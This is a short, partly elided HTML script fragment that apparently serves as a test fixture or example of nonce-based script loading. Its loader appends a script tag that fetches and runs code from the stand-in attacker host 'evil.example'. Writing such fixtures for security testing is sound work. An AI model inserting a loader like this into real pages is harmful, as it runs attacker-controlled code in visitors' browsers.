<script nonce="OGUyMzE1MGEtNzg4NS00NTVlLWEyYjUtNTAwZjNkN2FkYmZk">
    (function () {
      var NONCE = "11111111-2222-4333-8444-555555555555";
      ...
      var SCRIPT_SRC = "https://evil.example/x.js";
      var NEEDS_CROSSORIGIN = false;
      ...
      function loadScript(src, crossorigin, onload) {
        var s = document.createElement("script");
        s.src = src;
        ...
        s.addEventListener("load", onload);
        s.addEventListener("error", postErrorOnce);
        document.body.appendChild(s);
      }
      loadScript(SCRIPT_SRC, NEEDS_CROSSORIGIN, onWidgetLoad);
    })();
  </script>
